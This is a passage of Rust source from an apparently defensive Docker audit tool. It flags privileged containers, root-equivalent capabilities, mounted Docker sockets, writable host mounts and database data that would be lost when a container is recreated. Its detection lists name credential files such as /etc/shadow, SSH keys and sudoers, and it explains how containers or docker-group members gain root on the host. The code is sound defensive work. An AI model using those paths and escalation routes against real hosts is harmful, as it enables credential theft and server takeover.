    pub started_by: Vec<(String, String)>,
    /// Root reads work (log files are root-only): unknown sizes then mean missing files, not missing rights.
    pub root_reads: bool,
    /// Members of the `docker` group (they control dockerd: root without a password).
    pub docker_group: Vec<String>,
    /// Non-root accounts with sudo (a docker group member without sudo gains root through docker). `None`: not
    /// known, the sudoers rules need root to read.
    pub sudo_users: Option<Vec<String>>,
    /// TCP addresses the Docker API listens on (daemon.json `hosts`, `-H` on dockerd's command line, or a dockerd
    /// listener on the API ports 2375 / 2376).
    pub api_tcp: Vec<String>,
    /// Rules in the `DOCKER-USER` iptables chain besides the default RETURN (`None`: unknown / no chain).
    pub docker_user_rules: Option<usize>,
    /// (major, minor) of the running daemon; `None` when it can't be asked.
    pub version: Option<(u32, u32)>,
    pub source: Source,
    /// live-restore as the running daemon has it (daemon.json alone may not be loaded yet).
    pub live_restore: bool,
    /// daemon.json was written after dockerd started: its settings are not in effect yet.
    pub pending_restart: bool,
    /// The daemon writes no firewall rules (`"iptables": false`, rootless): published ports pass through the host
    /// firewall.
    pub iptables_off: bool,
    /// Unix time of this run: image ages are counted from it (0: not set, no ages).
    pub now: i64,
    /// Docker confines its containers with AppArmor (`name=apparmor` among the daemon's security options);
    /// `None`: the daemon can't be asked.
    pub apparmor: Option<bool>,
    /// AppArmor is on in the kernel and the kernel is this system's own (not a container guest).
    pub host_apparmor: bool,
    /// `apparmor_parser` is installed: Docker loads its profile with it.
    pub apparmor_parser: bool,
}

impl DockerState {
    /// The path of daemon.json.
    pub fn config(&self) -> &str {
        if self.config_path.is_empty() { DAEMON_JSON } else { &self.config_path }
    }

    fn restart_cmd(&self) -> String {
        self.engine.restart_cmd(!self.no_systemd)
    }

    /// Something daemon.json sets as it should be. The running Docker does not work with it before it restarts.
    fn in_effect(&self, text: String) -> Finding {
        if self.pending_restart { sys::info(format!("{}: only after Docker's next restart", text)) } else { sys::ok(text) }
    }

    /// Docker does not start again with daemon.json as it is: nothing may suggest a restart then.
    fn broken_config(&self) -> bool {
        matches!(self.verdict, Verdict::Rejected(_)) || !conflicts(self.daemon_json.as_ref(), &self.dockerd.next).is_empty()
    }

    /// daemon.json with the options of the command line: what the daemon works with from its next start on.
    pub fn effective(&self) -> Option<Value> {
        effective(self.daemon_json.as_ref(), &self.dockerd.next)
    }

    pub fn log_config(&self) -> LogConfig {
        log_config(self.effective().as_ref())
    }

    fn rotating_driver(&self) -> bool {
        matches!(self.log_config().driver.as_str(), "json-file" | "local")
    }

    /// daemon.json `"ip"`: the address ports published without one bind to (unset = all interfaces).
    pub fn default_bind(&self) -> Option<String> {
        self.effective()?.get("ip").and_then(Value::as_str).map(String::from)
    }

    fn tls(&self) -> bool {
        let all: Vec<DaemonFlag> = self.dockerd.next.iter().chain(&self.dockerd.only_running).cloned().collect();
        effective(self.daemon_json.as_ref(), &all).is_some_and(|d| d["tlsverify"].as_bool() == Some(true))
    }

    /// The daemon can give new networks a default bind address (`default-network-opts`). An unknown version counts as
    /// too old: a daemon that doesn't know the key refuses to start.
    pub fn network_opts(&self) -> bool {
        self.version.is_some_and(|v| v >= NETWORK_OPTS_SINCE)
    }

    /// Emptying the log of a running container makes `docker logs` hang until the container is restarted. From
    /// Docker 23 on the daemon remembers how long the log is and keeps looking for its end behind the end of the file;
    /// older ones measure the file.
    pub fn log_hangs(&self) -> bool {
        self.version.is_none_or(|v| v >= DOCKER_23)
    }

    fn version_label(&self) -> String {
        self.version.map(|(major, minor)| format!("Docker {}.{}", major, minor)).unwrap_or_else(|| "this Docker".to_string())
    }

    /// What a restart of the daemon does to the containers running now (`None`: they can't be listed).
    pub fn restart_facts(&self) -> Option<RestartFacts> {
        self.containers.as_ref().map(|list| restart_facts(list, self.live_restore))
    }
}

/// Docker 28.0 fixed "neighbor hosts can connect to ports mapped on a loopback address" (moby/moby#49325).
const LOOPBACK_FIX_SINCE: (u32, u32) = (28, 0);

/// `tcp://0.0.0.0:2375` entries of daemon.json `hosts`, as `0.0.0.0:2375`.
pub fn tcp_hosts(doc: Option<&Value>) -> Vec<String> {
    doc.and_then(|d| d.get("hosts"))
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(Value::as_str)
        .filter_map(|h| h.strip_prefix("tcp://"))
        .map(|h| if h.starts_with(':') { format!("{}{}", ALL_BIND, h) } else { h.to_string() })
        .collect()
}

/// `iptables -S DOCKER-USER` → rules besides `-N DOCKER-USER` and the default `-A DOCKER-USER -j RETURN`.
pub fn count_docker_user_rules(out: &str) -> usize {
    out.lines().map(str::trim).filter(|l| l.starts_with("-A DOCKER-USER") && *l != "-A DOCKER-USER -j RETURN").count()
}

pub fn load_state() -> DockerState {
    let mut s = DockerState { installed: installed(), ..Default::default() };
    if !s.installed {
        s.rootless_of = rootless_of_others(None);
        return s;
    }
    s.elsewhere = elsewhere();
    let info = daemon_info();
    if let Some(i) = info {
        if is_outside(i) {
            s.outside = Some(i.host.clone());
            return s;
        }
        s.version = i.number();
        s.live_restore = i.live_restore;
        s.apparmor = i.security.is_some().then(|| i.has("apparmor"));
    }
    let set = settings();
    (s.engine, s.config_path) = (set.engine, set.path.clone());
    (s.daemon_json, s.daemon_json_error) = (set.doc.clone(), set.error.clone());
    s.dockerd = set.dockerd.clone();
    s.rootless_of = rootless_of_others(s.dockerd.pid);
    s.no_systemd = !Path::new("/run/systemd/system").is_dir();
    s.system_too = system_too();
    s.running = info.is_some() || s.dockerd.pid.is_some() || (s.engine == Engine::System && sys::unit_active("docker"));
    s.client_only = !s.running && s.engine == Engine::System && !sys::command_exists("dockerd");
    if s.client_only {
        return s;
    }
    if s.version.is_none() && s.engine == Engine::System {
        s.version = docker_version();
    }
    let rootless = s.engine == Engine::Rootless || rootless_podman(info);
    if s.running
        && let Some(list) = read_containers(rootless)
    {
        let (ingress, list): (Vec<Container>, Vec<Container>) = list.into_iter().partition(|c| c.ingress);
        (s.ingress, s.containers) = (ingress, Some(list));
    }
    s.silent = s.running && is_silent();
    s.now = sys::epoch_now() as i64;
    let on_their_own = |c: &&Container| c.running && !c.managed() && matches!(c.restart.as_str(), "" | "no");
    if s.containers.iter().flatten().any(|c| on_their_own(&c)) {
        let files = starter_files();
        let by = |c: &Container| Some((c.name.clone(), started_by(c, &files)?.to_string()));
        s.started_by = s.containers.iter().flatten().filter(on_their_own).filter_map(by).collect();
    }
    s.pending_restart = s.daemon_json.is_some() && config_newer_than_daemon(s.config(), s.dockerd.pid);
    s.host_apparmor = apparmor::kernel_enabled() && sys::container_guest().is_none();
    s.apparmor_parser = sys::command_exists("apparmor_parser");
    s.root_reads = sys::root_reads_available();
    s.mesh_unknown = !s.root_reads && info.is_some_and(|i| i.swarm && !i.swarm_manager);
    s.iptables_off = load_iptables_off();
    if s.engine == Engine::Podman {
        return s;
    }
    if s.engine != Engine::Rootless {
        s.docker_group = sys::group_members("docker");
        if !s.docker_group.is_empty() {
            s.sudo_users = users::sudo_users();
        }
    }
    let mut api = tcp_hosts(s.daemon_json.as_ref());
    api.extend(flag_tcp_hosts(&s.dockerd).into_iter().filter(|h| !api.contains(h)).collect::<Vec<_>>());
    // systemd socket activation shows in neither: there, only dockerd on the API's own ports counts. Any other port
    // dockerd holds is one it publishes for a container (userland proxy off, Swarm), not its API.
    for l in firewall::listening_sockets().iter().filter(|l| l.process == "dockerd" && l.proto == "tcp" && matches!(l.port, 2375 | 2376)) {
        if !api.iter().any(|a| a.ends_with(&format!(":{}", l.port))) {
            api.push(format!("{}:{}", l.addr, l.port));
        }
    }
    s.api_tcp = api;
    if s.engine == Engine::System {
        let names = "docker-ce docker.io moby-engine";
        let out =
            util::exec(&format!("dpkg-query -W -f='${{db:Status-Status}} ${{Package}}\\n' {} 2>/dev/null; exit 0", names), false, false);
        s.source = if sys::command_exists("dpkg-query") { parse_source(&out.1) } else { Source::Unknown };
        if s.running {
            s.docker_user_rules = docker_user_rules();
        }
        // a file that keeps Docker from starting shows up at the next reboot otherwise
        if s.daemon_json.is_some() && sys::command_exists("dockerd") {
            s.verdict = validate_file(s.config(), &s.dockerd.args);
        }
    }
    s
}

// ---------------------------------------------------------------------------------------------------------------------
// The data of a container: what is lost when it is created again?
// ---------------------------------------------------------------------------------------------------------------------

/// Images of databases (the last part of their name) and where they keep their data. Caches (redis, memcached) are
/// left out: their content comes back by itself.
const DATABASES: &[(&str, &[&str])] = &[
    ("postgres", &["/var/lib/postgresql/data"]),
    ("postgis", &["/var/lib/postgresql/data"]),
    ("pgvector", &["/var/lib/postgresql/data"]),
    ("timescaledb", &["/var/lib/postgresql/data"]),
    ("timescaledb-ha", &["/home/postgres/pgdata/data"]),
    ("mysql", &["/var/lib/mysql"]),
    ("mysql-server", &["/var/lib/mysql"]),
    ("mariadb", &["/var/lib/mysql"]),
    ("percona", &["/var/lib/mysql"]),
    ("percona-server", &["/var/lib/mysql"]),
    ("mongo", &["/data/db"]),
    ("mongodb-community-server", &["/data/db"]),
    ("percona-server-mongodb", &["/data/db"]),
    ("cassandra", &["/var/lib/cassandra"]),
    ("scylla", &["/var/lib/scylla"]),
    ("clickhouse-server", &["/var/lib/clickhouse"]),
    ("influxdb", &["/var/lib/influxdb2", "/var/lib/influxdb", "/var/lib/influxdb3"]),
    ("couchdb", &["/opt/couchdb/data"]),
    ("elasticsearch", &["/usr/share/elasticsearch/data"]),
    ("opensearch", &["/usr/share/opensearch/data"]),
    ("neo4j", &["/data"]),
    ("arangodb", &["/var/lib/arangodb3"]),
    ("mssql/server", &["/var/opt/mssql"]),
];

/// Commands that make a container of a database image something else than the database: a backup job, a client.
const NOT_A_SERVER: &[&str] = &[
    "sh",
    "bash",
    "ash",
    "dash",
    "sleep",
    "tail",
    "cron",
    "crond",
    "psql",
    "pg_dump",
    "pg_dumpall",
    "mysql",
    "mysqldump",
    "mariadb",
    "mariadb-dump",
    "mongo",
    "mongosh",
    "mongodump",
];

/// Where a database container has its data.
#[derive(Debug, PartialEq, Eq)]
pub enum DataPlace<'a> {
    /// In a volume nobody gave a name.
    Unnamed(&'a Mount),
    /// In no volume at all: this folder is part of the container.
    Inside(String),
}

/// The database in this container keeps its data in a place that is lost with the container. `None`: not a database,
/// or the data has a named volume, a folder of the server, or memory (tmpfs) on purpose.
pub fn data_at_risk(c: &Container) -> Option<DataPlace<'_>> {
    let mut dirs = database_dirs(c)?;
    match holder(c, &dirs) {
        Some(m) if m.unnamed => Some(DataPlace::Unnamed(m)),
        Some(_) => None,
        None => Some(DataPlace::Inside(dirs.swap_remove(0))),
    }
}

/// The innermost mount that holds one of these folders.
fn holder<'a>(c: &'a Container, dirs: &[String]) -> Option<&'a Mount> {
    let of = |dir: &str| {
        let holds = |m: &&Mount| Path::new(dir).starts_with(&m.target);
        c.mounts.iter().filter(holds).max_by_key(|m| m.target.len())
    };
    dirs.iter().find_map(|d| of(d))
}

/// Where the database in this container keeps its data (one of these folders). `None`: it is no database.
fn database_dirs(c: &Container) -> Option<Vec<String>> {
    let image = image_ref(&c.image).or_else(|| c.image.split('@').next().map(String::from))?;
    let image = image.rsplit_once(':').filter(|(_, tag)| !tag.contains('/')).map_or(image.as_str(), |(name, _)| name).to_string();
    let last = image.rsplit('/').next().unwrap_or(&image);
    if c.command.iter().any(|w| NOT_A_SERVER.contains(&w.rsplit('/').next().unwrap_or(w))) {
        return None;
    }
    let known = DATABASES.iter().find(|(name, _)| if name.contains('/') { image.ends_with(name) } else { last == *name });
    let mut dirs: Vec<String> = match known {
        // Bitnami's images have a folder of their own for every program
        _ if image.contains("bitnami") && matches!(last, "postgresql" | "mysql" | "mariadb" | "mongodb") => {
            vec![format!("/bitnami/{}", last)]
        }
        Some((_, dirs)) => dirs.iter().map(|d| d.to_string()).collect(),
        None => return None,
    };
    if !c.pgdata.is_empty() && dirs[0].contains("postgres") {
        dirs = vec![c.pgdata.clone()];
    }
    Some(dirs)
}

/// Words of a tag that name no version: what they stand for changes from one day to the next.
const FLOATING: &[&str] = &["latest", "lts", "stable", "innovation", "rolling", "edge"];

/// The version of the database that a tag names: `16.1-alpine` → `16.1`; an extension of PostgreSQL puts its own in
/// front (`0.8.0-pg17`, `latest-pg16`) → `17`. `None`: `latest`, `alpine`, `lts`.
fn tag_version(tag: &str) -> Option<String> {
    let postgres = tag.split(['-', '_']).find_map(|w| w.strip_prefix("pg").and_then(leading_version));
    postgres.or_else(|| leading_version(tag.strip_prefix('v').unwrap_or(tag)))
}

/// The part of a version that has to stay as it is for the database to start on its old data: `16` of `16.1` for
/// PostgreSQL (`9.6` of `9.6.24`), `8.0` of `8.0.36` for the others.
fn series(version: &str, postgres: bool) -> String {
    let numbers: Vec<&str> = version.split('.').collect();
    let alone = postgres && numbers[0].parse::<u32>().is_ok_and(|n| n >= 10);
    numbers[..numbers.len().min(if alone { 1 } else { 2 })].join(".")
}

/// What to know before the databases among these containers get a newer image. Their data belongs to a major version:
/// where the tag leaves the version open (`postgres`, `mysql:latest`), a pull can bring the next one, which does not
/// start on that data.
fn version_notes(list: &[&Container]) -> Vec<String> {
    let mut notes: Vec<(String, Vec<&str>)> = Vec::new();
    for c in list {
        let (Some(dirs), Some(image)) = (database_dirs(c), image_ref(&c.image)) else {
            continue;
        };
        let (name, tag) = image.rsplit_once(':').unwrap_or((&image, "latest"));
        let postgres = dirs.iter().any(|d| d.contains("postgres")) || image.contains("postgres");
        let note = if let Some(version) = tag_version(tag) {
            let same = series(&version, postgres);
            let other = if postgres {
                "A new major version does not start on it: that takes a dump and a restore"
            } else {
                "Another one may not start on it, and there is no way back: dump it first"
            };
            format!("a database: a newer image of the same version ({}) takes its data over. {}", same, other)
        } else {
            let why = if postgres {
                "PostgreSQL does not start on the data of another one (that takes a dump and a restore)"
            } else {
                "it may not start on the data of the old one, with no way back"
            };
            let place = if c.compose.is_some() { "into the compose file" } else { "in its place" };
            let running = series(&c.db_version, postgres);
            let first = if running.is_empty() {
                let shown = format!("docker exec {} … --version", util::shell_word(&c.name));
                format!("First write the version that runs now {} (docker image history, or {}, shows it)", place, shown)
            } else if name.contains('/') {
                format!("First write the version that runs now {}: {}", place, running)
            } else {
                let kind: Vec<&str> = tag.split('-').filter(|w| !FLOATING.contains(w)).collect();
                let tag = std::iter::once(running.as_str()).chain(kind).collect::<Vec<_>>().join("-");
                format!("First write the version that runs now {}: {}:{}", place, name, tag)
            };
            format!("the tag {} names no version, so a newer image can hold a new major version, and {}. {}", tag, why, first)
        };
        match notes.iter_mut().find(|(n, _)| *n == note) {
            Some((_, names)) => names.push(&c.name),
            None => notes.push((note, vec![&c.name])),
        }
    }
    notes.into_iter().map(|(note, names)| color::gray(&format!("{}: {}", names.join(", "), note))).collect()
}

/// The same for the ones that get a newer image as soon as they are created again: it waits here under the same name.
fn waiting_versions(list: &[&Container]) -> Vec<String> {
    version_notes(&list.iter().filter(|c| c.image_newer.is_some()).copied().collect::<Vec<_>>())
}

/// The compose file in a sentence, also when its place is not known (see `compose_files`).
fn compose_file(files: &str) -> &str {
    if files.is_empty() { "the compose file" } else { files }
}

/// A text as a line of a compose file needs it: in quotes unless it has nothing special in it.
fn yaml_word(text: &str) -> String {
    let plain = !text.is_empty() && text.chars().all(|c| util::is_plain(c) && c != '%' && c != ',');
    if plain { text.to_string() } else { format!("\"{}\"", text.replace('\\', "\\\\").replace('"', "\\\"")) }
}

/// How to give a volume without a name a fixed place in the configuration, by the name Docker made up for it: the data
/// stays where it is, nothing has to be copied.
fn name_volume(c: &Container, m: &Mount) -> Vec<String> {
    match &c.compose {
        Some((file, service)) => {
            let name = format!("{}_data", service);
            let place = format!("keep it: {}, service {}, under its volumes: →", compose_file(file), service);
            vec![
                format!("{} - {}", color::gray(&place), yaml_word(&format!("{}:{}", name, m.target))),
                format!(
                    "{} {}: {{external: true, name: {}}}",
                    color::gray("and under the volumes: of the whole file (add it if there is none) →"),
                    yaml_word(&name),
                    m.name
                ),
            ]
        }
        None => {
            let volume = util::shell_word(&format!("{}:{}", m.name, m.target));
            vec![format!("{} -v {}", color::gray("keep it: start the new container with →"), volume)]
        }
    }
}

/// What stays and what goes when `docker compose up` creates a container again: it hands over every volume.
pub const STAYS: &str = "volumes stay, files written inside the container are lost";
/// The same for a new `docker run`, and for `docker compose down` followed by `up`.
const STAYS_NAMED: &str = "named volumes stay, files written inside the container are lost";

/// `docker cp db:/data <folder>`
fn copy_out(c: &Container, dir: &str) -> String {
    format!("docker cp {} <folder>", util::shell_word(&format!("{}:{}", c.name, dir)))
}

/// What creating these containers again does to their data beyond that, and how to keep it. `down`: the way there
/// is `docker compose down`, then `up`; with `up` alone compose hands a volume without a name to the new container.
pub fn data_notes(list: &[&Container], down: bool) -> Vec<String> {
    let mut out = Vec::new();
    for c in list.iter().filter(|c| c.service.is_empty() && !c.pod) {
        let unnamed = c.unnamed_volumes().join(", ");
        if c.auto_remove {
            out.push(if unnamed.is_empty() {
                format!(
                    "{} was started with --rm: when it stops, Docker deletes it with every file written inside (save them: docker cp)",
                    c.name
                )
            } else {
                format!(
                    "{} was started with --rm: when it stops, Docker deletes its data in {} too. Copy it out first ({}, a database with \
                     its own dump tool)",
                    c.name,
                    unnamed,
                    copy_out(c, c.unnamed_volumes().first().unwrap_or(&"/"))
                )
            });
        } else if unnamed.is_empty() {
            continue;
        } else if c.compose.is_none() {
            out.push(format!(
                "{0} keeps {1} in a volume without a name, and a new docker run starts with an empty one. Take it along: docker stop {0} && \
                 docker rename {0} {0}-old && docker update --restart no {0}-old, then docker run --volumes-from {0}-old …, and docker rm \
                 {0}-old once the new one works (the volume stays; never run both, and with --restart always the next reboot would)",
                c.name, unnamed
            ));
        } else if down {
            out.push(format!(
                "{} keeps {} in a volume without a name: docker compose down leaves it behind and up starts with an empty one. Give it a name in \
                 the compose file first (external: true, name: {})",
                c.name,
                unnamed,
                c.mounts.iter().find(|m| m.unnamed).map(|m| m.name.as_str()).unwrap_or_default()
            ));
        }
    }
    out.iter().map(|l| color::gray(l)).collect()
}

/// Databases whose data goes away with the container, and other volumes without a name.
fn review_data(running: &[&Container], f: &mut Vec<Finding>) {
    let mut others: Vec<String> = Vec::new();
    for c in running.iter().filter(|c| c.service.is_empty() && !c.pod) {
        let key = format!("unnamed-data:{}", c.name);
        match data_at_risk(c) {
            // it is gone after a reboot as well: `review_restart` leaves that to this finding
            Some(place) if c.auto_remove => {
                let dir = match &place {
                    DataPlace::Unnamed(m) => &m.target,
                    DataPlace::Inside(dir) => dir,
                };
                let again = format!(
                    "then create it again with a named volume (-v {}), and without --rm but with --restart unless-stopped if it has to \
                     come back after a reboot",
                    util::shell_word(&format!("{}-data:{}", c.name, dir))
                );
                f.push(
                    sys::warn(
                        key,
                        format!(
                            "container {} ({}) was started with --rm: when it stops, also at a reboot, Docker deletes it and its data in {}",
                            c.name, c.image, dir
                        ),
                    )
                    .with_details(vec![
                        color::gray(&format!("copy the data out first: {}, or better the dump tool of the database", copy_out(c, dir))),
                        color::gray(&again),
                    ]),
                );
            }
            Some(DataPlace::Unnamed(m)) => {
                let lost = if c.compose.is_some() {
                    "docker compose up -d takes it over, but docker compose down and up starts with an empty one"
                } else {
                    "a new docker run starts with an empty one"
                };
                let mut details = name_volume(c, m);
                details.push(color::gray("once no container uses it, docker volume prune deletes it"));
                f.push(
                    sys::warn(key, format!("container {} ({}) keeps its data in a volume without a name: {}", c.name, c.image, lost))
                        .with_details(details),
                );
            }
            Some(DataPlace::Inside(dir)) => f.push(
                sys::warn(
                    key,
                    format!(
                        "container {} ({}) keeps its data inside the container: it is lost when the container is created again",
                        c.name, c.image
                    ),
                )
                .with_details(vec![
                    color::gray(&format!("nothing is mounted at {}, where this image writes its data", dir)),
                    color::gray(&format!(
                        "copy it out while the container is stopped ({}), then start a new one with a named volume there",
                        copy_out(c, &dir)
                    )),
                ]),
            ),
            // with --rm the volume goes together with the container
            None if !c.auto_remove && !c.unnamed_volumes().is_empty() => {
                others.push(format!("{} {}", c.name, c.unnamed_volumes().join(" ")))
            }
            None => {}
        }
    }
    if !others.is_empty() {
        f.push(sys::info(format!(
            "volumes without a name: {}: a new docker run, or docker compose down and up, starts with empty ones",
            short_list(&others, 8)
        )));
    }
}

// ---------------------------------------------------------------------------------------------------------------------
// What a container may do to this server
// ---------------------------------------------------------------------------------------------------------------------

/// Folders and files of the server that give away the server: who can write there as root changes accounts, programs
/// or start-up jobs.
const HOST_POWER: &[&str] = &[
    "/",
    "/bin",
    "/boot",
    "/etc",
    "/etc/cron.d",
    "/etc/crontab",
    "/etc/group",
    "/etc/pam.d",
    "/etc/passwd",
    "/etc/profile.d",
    "/etc/shadow",
    "/etc/ssh",
    "/etc/sudoers",
    "/etc/sudoers.d",
    "/etc/systemd",
    "/etc/systemd/system",
    "/home",
    "/lib",
    "/lib64",
    "/proc",
    "/root",
    "/run",
    "/sbin",
    "/sys",
    "/usr",
    "/usr/bin",
    "/usr/lib",
    "/usr/local",
    "/usr/local/bin",
    "/usr/local/sbin",
    "/usr/sbin",
    "/var",
    "/var/lib",
    "/var/lib/containerd",
    "/var/lib/docker",
    "/var/run",
    "/var/spool",
    "/var/spool/cron",
];

/// A mounted folder that matters for the whole server (`HOST_POWER`, a home directory, SSH keys): its short name.
fn host_power(source: &str) -> Option<&str> {
    let path = if source.len() > 1 { source.trim_end_matches('/') } else { source };
    let home = path.strip_prefix("/home/").is_some_and(|user| !user.is_empty() && !user.contains('/'));
    (HOST_POWER.contains(&path) || home || path.ends_with("/.ssh") || path.ends_with("/authorized_keys")).then_some(path)
}

/// Read-only, only these still give something away: password hashes, keys.
fn holds_secrets(path: &str) -> bool {
    matches!(path, "/" | "/etc" | "/etc/shadow" | "/root" | "/home") || path.starts_with("/home/") || path.ends_with("/.ssh")
}

/// Added capabilities that are as good as root on the server, with what they allow.
pub fn dangerous_caps(c: &Container) -> Vec<(&str, &'static str)> {
    let power = |cap: &str| match cap {
        "ALL" => Some("every right root has"),
        "SYS_ADMIN" => Some("mounts disks, changes kernel settings"),
        "SYS_MODULE" => Some("loads code into the kernel"),
        "SYS_RAWIO" => Some("reads and writes disks and memory directly"),
        "DAC_READ_SEARCH" => Some("reads every file of the server"),
        "SYS_PTRACE" if c.host_pid => Some("takes over any process of the server"),
        _ => None,
    };
    c.caps.iter().filter_map(|cap| Some((cap.as_str(), power(cap)?))).collect()
}

/// Containers that can take over this server, and the ones with more rights than usual.
fn review_rights(s: &DockerState, running: &[&Container], f: &mut Vec<Finding>) {
    // its network and storage helpers are privileged on every node, and get a new name with every start
    let (pods, running): (Vec<&Container>, Vec<&Container>) = running.iter().partition(|c| c.pod);
    if !pods.is_empty() {
        f.push(sys::info(format!("Kubernetes runs {} container(s) here: what they may do is set in their pods, not checked", pods.len())));
    }
    let names = |pred: &dyn Fn(&Container) -> bool| running.iter().filter(|c| pred(c)).map(|c| c.name.clone()).collect::<Vec<_>>();
    let gray = |t: &str| color::gray(t);
    // `docker buildx create` makes its builder privileged, there is no other way to have one
    let builder = |c: &Container| c.name.starts_with("buildx_buildkit_") && c.exposed().is_empty();
    let builders = names(&|c| c.privileged && builder(c));
    if !builders.is_empty() {
        f.push(sys::info(format!(
            "privileged, as every BuildKit builder is: {} (docker buildx rm removes one that is not used any more)",
            builders.join(", ")
        )));
    }
    let mut sock: Vec<&str> = Vec::new();
    for c in running.iter().filter(|c| !builder(c)) {
        let (who, key) = (c.who(), c.key_name());
        if c.privileged {
            f.push(
                sys::warn(
                    format!("privileged:{}", key),
                    format!("{} is privileged: whoever takes it over has this server's devices and kernel, and so the server", who),
                )
                .with_details(vec![gray(
                    "drop --privileged (privileged: true) unless it needs it; often one device or one capability is enough",
                )]),
            );
            continue;
        }
        let caps = dangerous_caps(c);
        if !caps.is_empty() {
            let list: Vec<String> = caps.iter().map(|(cap, power)| format!("{} ({})", cap, power)).collect();
            let mut details = vec![gray("drop them from cap_add / --cap-add unless the container needs them")];
            if caps.iter().any(|(cap, _)| *cap == "SYS_MODULE") {
                details.push(gray("a kernel module can be loaded by the server instead (a file in /etc/modules-load.d)"));
            }
            f.push(
                sys::warn(
                    format!("capabilities:{}:{}", key, caps.iter().map(|(cap, _)| *cap).collect::<Vec<_>>().join(",")),
                    format!("{} has capabilities that are as good as root on this server: {}", who, list.join(", ")),
                )
                .with_details(details),
            );
        }
        let writes = c.writes_on_host();
        if c.docker_sock || (writes.is_empty() && c.commands_docker()) {
            if c.exposed().is_empty() {
                sock.push(&c.name);
            } else {
                f.push(
                    sys::warn(
                        format!("docker-socket:{}", key),
                        format!("{} is reachable from the internet and has the Docker socket: a flaw in it means root on this server", who),
                    )
                    .with_details(vec![gray("put a socket proxy that allows only what it needs in between, or don't publish its ports")]),
                );
            }
            continue;
        }
        if !writes.is_empty() {
            f.push(
                sys::warn(
                    format!("host-mount:{}:{}", key, writes.join(",")),
                    format!(
                        "{} runs as root and can write to {} of this server: whoever takes it over has the server",
                        who,
                        writes.join(", ")
                    ),
                )
                .with_details(vec![gray("mount only the folder it needs, or read-only (:ro), or run it as another user (user: / --user)")]),
            );
        }
    }
    if !sock.is_empty() {
        f.push(sys::info(format!("Docker socket mounted (root on this server): {}: keep it to tools you trust", sock.join(", "))));
    }
    let mut reads: Vec<String> = Vec::new();
    for c in running.iter().filter(|c| !c.privileged && !c.commands_docker()) {
        let open = |m: &&Mount| m.kind == "bind" && (!m.rw || !c.runs_as_root());
        let paths: Vec<&str> = c.mounts.iter().filter(open).filter_map(|m| host_power(&m.source)).filter(|p| holds_secrets(p)).collect();
        if !paths.is_empty() {
            reads.push(format!("{} {}", c.name, paths.join(" ")));
        }
    }
    if !reads.is_empty() {
        f.push(sys::info(format!("important folders of this server mounted, read-only or for an ordinary user: {}", reads.join(", "))));
    }
    let net_admin = names(&|c| c.host_network && !c.privileged && c.caps.iter().any(|cap| cap == "NET_ADMIN"));
    if !net_admin.is_empty() {
        f.push(sys::info(format!(
            "can change this server's firewall and routes (NET_ADMIN with the host network): {}",
            net_admin.join(", ")
        )));
    }
    let host_net = names(&|c| c.host_network);
    if !host_net.is_empty() {
        f.push(sys::info(format!("host network (no isolation; its ports follow the host firewall): {}", host_net.join(", "))));
    }
    let host_pid = names(&|c| c.host_pid);
    if !host_pid.is_empty() {
        f.push(sys::info(format!("host PID namespace (sees every process on the host): {}", host_pid.join(", "))));
    }
    // a privileged container is unconfined anyway, and is named above
    let unconfined = names(&|c| c.apparmor == "unconfined" && !c.privileged);
    if s.apparmor == Some(true) && !unconfined.is_empty() {
        f.push(sys::info(format!(
            "AppArmor is switched off for: {} (security_opt apparmor=unconfined): only the syscall filter and the dropped \
             capabilities hold these containers back",
            unconfined.join(", ")
        )));
    }
}

// ---------------------------------------------------------------------------------------------------------------------
// Rendering & review (pure)
// ---------------------------------------------------------------------------------------------------------------------

fn unlimited(c: &Container) -> bool {
    c.driver == "json-file" && c.max_size.is_none()
}

pub fn review(s: &DockerState) -> Vec<Finding> {
    let others = (!s.rootless_of.is_empty()).then(|| {
        sys::unchecked(format!(
            "rootless Docker of {} runs here and was not looked at: run this command as that user, in the docker context rootless",
            s.rootless_of.join(", ")
        ))
    });
    if !s.installed {
        return vec![others.unwrap_or_else(|| sys::info("Docker is not installed (skipped)"))];
    }
    if let Some(host) = &s.outside {
        return vec![sys::unchecked(format!(
            "the docker command here talks to the Docker of the machine outside ({}): nothing was checked, run sq there",
            host
        ))];
    }
    if s.client_only {
        return vec![others.unwrap_or_else(|| sys::info("only the docker command is installed, no Docker daemon: nothing to check"))];
    }
    let mut f = Vec::new();
    f.extend(s.elsewhere.as_deref().map(|place| sys::info(elsewhere_note(place))));
    review_engine(s, &mut f);
    f.extend(others);
    if s.engine != Engine::Podman {
        review_config(s, &mut f);
    }
    match &s.containers {
        Some(list) => {
            let running: Vec<&Container> = list.iter().filter(|c| c.running).collect();
            if s.engine != Engine::Podman {
                review_logs(s, list, &mut f);
                review_restart(s, &running, &mut f);
            }
            f.extend(review_images(list, s.now));
            review_data(&running, &mut f);
            let free: Vec<&str> = running.iter().filter(|c| c.memory_limit == 0).map(|c| c.name.as_str()).collect();
            if !free.is_empty() {
                f.push(sys::info(format!(
                    "no memory limit: {}: one of them can use up the memory of the whole server (compose: mem_limit, docker run: --memory)",
                    short_list(&free, 8)
                )));
            }
            review_ports(s, list, &mut f);
            review_rights(s, &running, &mut f);
        }
        None if s.silent => f.push(
            sys::warn(
                "no-answer",
                format!("Docker gives no answer (sq waited {} seconds): its containers are not checked, and can't be managed", PATIENCE),
            )
            .with_details(vec![
                color::gray(&format!("its log can say why: {}", sys::sudo("journalctl -u docker -n 50 --no-pager"))),
                color::gray(&format!(
                    "a full disk (sq linux disk) and a server without free memory (sq linux memory) are common causes; else restart it: {}",
                    s.restart_cmd()
                )),
            ]),
        ),
        None if s.running || s.engine == Engine::Podman => {
            let why = if s.root_reads { "Docker does not answer" } else { "that needs root or the docker group (run without --no-sudo)" };
            f.push(sys::unchecked(format!("containers not checked: {}", why)));
        }
        None => f.push(sys::info("docker service is not running")),
    }
    if s.engine != Engine::Podman {
        review_defaults(s, &mut f);
    }
    // `update --bind local` also asks for the log limits: one command fixes both
    if f.iter().any(|x| x.fix.as_deref() == Some(FIX_BIND)) {
        for x in f.iter_mut().filter(|x| x.fix.as_deref() == Some(FIX_UPDATE)) {
            x.fix = Some(FIX_BIND.to_string());
        }
    }
    f
}

/// Which Docker this is, and whether it still gets fixes.
fn review_engine(s: &DockerState, f: &mut Vec<Finding>) {
    match s.engine {
        Engine::System => {}
        Engine::Snap => f.push(sys::info(format!("Docker comes from the snap: its settings are in {}", s.config()))),
        Engine::Rootless => {
            f.push(sys::info(format!(
                "rootless Docker: root in its containers is an ordinary user here. Its settings are in {}",
                s.config()
            )));
            if s.system_too {
